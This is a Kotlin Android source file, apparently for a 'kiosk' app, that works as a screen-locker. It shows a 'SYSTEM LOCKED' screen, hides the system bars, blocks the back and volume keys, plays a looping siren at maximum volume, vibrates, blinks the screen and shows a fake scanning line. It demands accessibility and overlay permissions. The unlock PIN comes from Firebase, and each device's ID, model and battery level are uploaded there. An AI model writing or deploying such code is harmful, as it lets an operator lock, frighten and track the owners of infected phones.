package com.kiosk.control

import android.animation.ObjectAnimator
import android.animation.ValueAnimator
import android.content.Context
import android.content.Intent
import android.graphics.BitmapFactory
import android.media.AudioManager
import android.media.MediaPlayer
import android.net.wifi.WifiManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.Settings
import android.view.KeyEvent
import android.view.View
import android.view.WindowManager
import android.widget.Button
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.view.WindowCompat
import androidx.core.view.WindowInsetsCompat
import androidx.core.view.WindowInsetsControllerCompat
import com.google.firebase.database.DataSnapshot
import com.google.firebase.database.DatabaseError
import com.google.firebase.database.FirebaseDatabase
import com.google.firebase.database.ValueEventListener
import java.net.URL

class MainActivity : AppCompatActivity() {

    private lateinit var passwordDisplay: TextView
    private lateinit var mainLayout: LinearLayout
    private lateinit var fakeGreenLine: View
    private lateinit var permissionStatusText: TextView
    private lateinit var lockTitle: TextView
    private lateinit var lockImage: ImageView
    
    private var enteredPassword = StringBuilder()
    private var correctPassword = "1234" // ডিফল্ট
    
    private var mediaPlayer: MediaPlayer? = null
    private var vibrator: Vibrator? = null
    private var wifiLock: WifiManager.WifiLock? = null
    private var networkMonitor: NetworkMonitor? = null
    private var isAlarmPlaying = false
    private var isUnlocked = false

    private val handler = Handler(Looper.getMainLooper())
    private lateinit var deviceId: String

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        window.addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON)
        window.attributes = window.attributes.apply { screenBrightness = 1.0f }
        
        WindowCompat.setDecorFitsSystemWindows(window, false)
        val controller = WindowInsetsControllerCompat(window, window.decorView)
        controller.hide(WindowInsetsCompat.Type.systemBars())
        controller.systemBarsBehavior = WindowInsetsControllerCompat.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE
        
        window.addFlags(WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED)

        vibrator = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator

        val wifiManager = applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        wifiLock = wifiManager.createWifiLock(WifiManager.WIFI_MODE_FULL_HIGH_PERF, "KioskWifiLock")
        wifiLock?.acquire()

        networkMonitor = NetworkMonitor(this)
        networkMonitor?.start()

        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)

        // অফলাইনেও ফায়ারবেস ডাটা ক্যাশ থেকে লোড করবে
        FirebaseDatabase.getInstance().setPersistenceEnabled(true)

        if (hasAllPermissions()) {
            startKioskModeFromCache()
        } else {
            showPermissionScreen()
        }
    }

    private fun hasAllPermissions(): Boolean {
        val overlay = Settings.canDrawOverlays(this)
        val writeSettings = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) Settings.System.canWrite(this) else true
        val battery = isIgnoringBatteryOptimizations()
        val accessibility = isAccessibilityServiceEnabled()
        return overlay && writeSettings && battery && accessibility
    }

    private fun isIgnoringBatteryOptimizations(): Boolean {
        val powerManager = getSystemService(Context.POWER_SERVICE) as PowerManager
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            powerManager.isIgnoringBatteryOptimizations(packageName)
        } else {
            true
        }
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        val service = packageName + "/" + MyAccessibilityService::class.java.canonicalName
        val enabled = Settings.Secure.getString(contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES)
        return enabled?.contains(service) == true
    }

    private fun showPermissionScreen() {
        setContentView(R.layout.activity_permission)
        
        permissionStatusText = findViewById(R.id.permissionStatusText)
        val btnGrant = findViewById<Button>(R.id.btnGrantPermission)
        
        updatePermissionStatus()

        btnGrant.setOnClickListener {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
                val intent = Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, android.net.Uri.parse("package:$packageName"))
                startActivityForResult(intent, 101)
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.System.canWrite(this)) {
                val intent = Intent(Settings.ACTION_MANAGE_WRITE_SETTINGS)
                intent.data = android.net.Uri.parse("package:$packageName")
                startActivityForResult(intent, 102)
            } else if (!isIgnoringBatteryOptimizations()) {
                val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                intent.data = android.net.Uri.parse("package:$packageName")
                startActivityForResult(intent, 103)
            } else if (!isAccessibilityServiceEnabled()) {
                val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                startActivityForResult(intent, 104)
            }
        }
    }

    private fun updatePermissionStatus() {
        val overlay = if (Settings.canDrawOverlays(this)) "✅ Overlay Permission" else "❌ Overlay Permission"
        val writeSettings = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && Settings.System.canWrite(this)) "✅ Write Settings" else "❌ Write Settings"
        val battery = if (isIgnoringBatteryOptimizations()) "✅ Battery Optimization" else "❌ Battery Optimization"
        val accessibility = if (isAccessibilityServiceEnabled()) "✅ Accessibility Service" else "❌ Accessibility Service"

        permissionStatusText.text = "$overlay\n$writeSettings\n$battery\n$accessibility"
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode in 101..104) {
            if (hasAllPermissions()) {
                startKioskModeFromCache()
            } else {
                showPermissionScreen()
            }
        }
    }

    // ==========================================
    // অফলাইনেও কাজ করবে, অনলাইন হলে আপডেট নেবে
    // ==========================================
    private fun startKioskModeFromCache() {
        val database = FirebaseDatabase.getInstance()
        
        // ফায়ারবেস থেকে ডাটা লোড (ক্যাশ বা অনলাইন)
        database.reference.child("settings").child("global")
            .addListenerForSingleValueEvent(object : ValueEventListener {
                override fun onDataChange(snapshot: DataSnapshot) {
                    if (snapshot.exists()) {
                        correctPassword = snapshot.child("password").getValue(String::class.java) ?: "1234"
                        val title = snapshot.child("lock_title").getValue(String::class.java) ?: "SYSTEM LOCKED"
                        val imgUrl = snapshot.child("lock_image_url").getValue(String::class.java) ?: ""
                        startKioskMode(title, imgUrl)
                    } else {
                        // ডাটা না থাকলে ডিফল্ট
                        startKioskMode("SYSTEM LOCKED", "")
                    }
                }

                override fun onCancelled(error: DatabaseError) {
                    // ইন্টারনেট না থাকলে বা অন্য কোনো সমস্যায় ডিফল্ট
                    startKioskMode("SYSTEM LOCKED", "")
                }
            })

        // ডিভাইস ডিটেইলস আপডেট (শুধু ইন্টারনেট থাকলে)
        updateDeviceDetailsInFirebase()
    }

    private fun updateDeviceDetailsInFirebase() {
        val database = FirebaseDatabase.getInstance()
        val deviceRef = database.reference.child("devices").child(deviceId)
        
        val batteryLevel = getBatteryLevel()
        val model = Build.MODEL
        val brand = Build.BRAND
        val androidVersion = Build.VERSION.RELEASE

        val deviceData = hashMapOf(
            "device_id" to deviceId,
            "model" to model,
            "brand" to brand,
            "android_version" to androidVersion,
            "battery_level" to "$batteryLevel%",
            "last_seen" to System.currentTimeMillis()
        )
        deviceRef.setValue(deviceData)
    }

    private fun getBatteryLevel(): Int {
        val batteryManager = getSystemService(Context.BATTERY_SERVICE) as android.os.BatteryManager
        return batteryManager.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    private fun startKioskMode(title: String, imgUrl: String) {
        setContentView(R.layout.activity_main)

        passwordDisplay = findViewById(R.id.passwordDisplay)
        mainLayout = findViewById(R.id.mainLayout)
        fakeGreenLine = findViewById(R.id.fakeGreenLine)
        lockTitle = findViewById(R.id.lockTitle)
        lockImage = findViewById(R.id.lockImage)

        lockTitle.text = title
        if (imgUrl.isNotEmpty()) {
            loadImageFromUrl(imgUrl)
        } else {
            lockImage.visibility = View.GONE
        }

        setupKeypad()
        startScreenBlink()
        startFakeGreenLine()

        isAlarmPlaying = true
        startVibration()
        playUserAudio()
        
        hideSystemBars()
    }

    private fun loadImageFromUrl(url: String) {
        Thread {
            try {
                val input = URL(url).openStream()
                val bitmap = BitmapFactory.decodeStream(input)
                runOnUiThread {
                    lockImage.setImageBitmap(bitmap)
                    lockImage.visibility = View.VISIBLE
                }
            } catch (e: Exception) {
                e.printStackTrace()
                runOnUiThread {
                    lockImage.visibility = View.GONE
                }
            }
        }.start()
    }

    private fun hideSystemBars() {
        WindowCompat.setDecorFitsSystemWindows(window, false)
        val controller = WindowInsetsControllerCompat(window, window.decorView)
        controller.hide(WindowInsetsCompat.Type.systemBars())
        controller.systemBarsBehavior = WindowInsetsControllerCompat.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE
    }

    override fun onWindowFocusChanged(hasFocus: Boolean) {
        super.onWindowFocusChanged(hasFocus)
        if (hasFocus && !isUnlocked) {
            hideSystemBars()
        }
    }

    private fun setupKeypad() {
        val buttons = listOf(
            R.id.btn1 to "1", R.id.btn2 to "2", R.id.btn3 to "3",
            R.id.btn4 to "4", R.id.btn5 to "5", R.id.btn6 to "6",
            R.id.btn7 to "7", R.id.btn8 to "8", R.id.btn9 to "9",
            R.id.btn0 to "0"
        )

        for ((id, digit) in buttons) {
            findViewById<Button>(id).setOnClickListener {
                if (enteredPassword.length < 8 && !isUnlocked) {
                    enteredPassword.append(digit)
                    updateDisplay()
                }
            }
        }

        findViewById<Button>(R.id.btnClear).setOnClickListener {
            if (!isUnlocked) {
                enteredPassword.clear()
                updateDisplay()
            }
        }

        findViewById<Button>(R.id.btnUnlock).setOnClickListener {
            if (enteredPassword.toString() == correctPassword) {
                isUnlocked = true
                stopAllAlarms()
                forceStopApp() 
            } else {
                Toast.makeText(this, "ACCESS DENIED", Toast.LENGTH_SHORT).show()
                enteredPassword.clear()
                updateDisplay()
            }
        }
    }

    private fun forceStopApp() {
        val service = packageName + "/" + MyAccessibilityService::class.java.canonicalName
        val enabledServices = Settings.Secure.getString(contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES) ?: ""
        val updatedServices = enabledServices.replace("$service:", "").replace(":$service", "").replace(service, "")
        Settings.Secure.putString(contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES, updatedServices)

        finishAffinity()
        System.exit(0)
    }

    private fun updateDisplay() {
        passwordDisplay.text = enteredPassword.toString().replace(Regex("."), "* ")
    }

    private fun playUserAudio() {
        try {
            val audioManager = getSystemService(AUDIO_SERVICE) as AudioManager
            audioManager.setStreamVolume(
                AudioManager.STREAM_MUSIC,
                audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC),
                0
            )

            mediaPlayer = MediaPlayer.create(this, R.raw.siren)
            
            if (mediaPlayer == null) {
                return
            }

            mediaPlayer?.isLooping = true
            mediaPlayer?.setVolume(1.0f, 1.0f)
            mediaPlayer?.start()

            mediaPlayer?.setOnCompletionListener {
                if (isAlarmPlaying) {
                    it.start()
                }
            }

        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun startVibration() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val pattern = longArrayOf(0, 1000, 1000)
                vibrator?.vibrate(VibrationEffect.createWaveform(pattern, 0))
            } else {
                @Suppress("DEPRECATION")
                vibrator?.vibrate(longArrayOf(0, 1000, 1000), 0)
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun stopAllAlarms() {
        isAlarmPlaying = false
        try {
            if (mediaPlayer?.isPlaying == true) mediaPlayer?.stop()
            mediaPlayer?.release()
            mediaPlayer = null
        } catch (e: Exception) { e.printStackTrace() }
        vibrator?.cancel()
        
        wifiLock?.let {
            if (it.isHeld) {
                it.release()
            }
        }

        networkMonitor?.stop()
    }

    private fun startScreenBlink() {
        val colorAnimator = ValueAnimator.ofArgb(0xFFFFFFFF.toInt(), 0xFFFFCCCC.toInt())
        colorAnimator.duration = 800
        colorAnimator.repeatCount = ValueAnimator.INFINITE
        colorAnimator.repeatMode = ValueAnimator.REVERSE
        colorAnimator.addUpdateListener { animation ->
            mainLayout.setBackgroundColor(animation.animatedValue as Int)
        }
        colorAnimator.start()
    }

    private fun startFakeGreenLine() {
        val animator = ObjectAnimator.ofFloat(fakeGreenLine, "translationY", -50f, 2500f)
        animator.duration = 1200
        animator.repeatCount = ObjectAnimator.INFINITE
        animator.start()
    }

    override fun onKeyDown(keyCode: Int, event: KeyEvent?): Boolean {
        if (keyCode == KeyEvent.KEYCODE_VOLUME_UP || 
            keyCode == KeyEvent.KEYCODE_VOLUME_DOWN || 
            keyCode == KeyEvent.KEYCODE_VOLUME_MUTE) {
            return true
        }
        return super.onKeyDown(keyCode, event)
    }

    override fun onBackPressed() {}

    override fun onDestroy() {
        super.onDestroy()
        stopAllAlarms()
    }
}
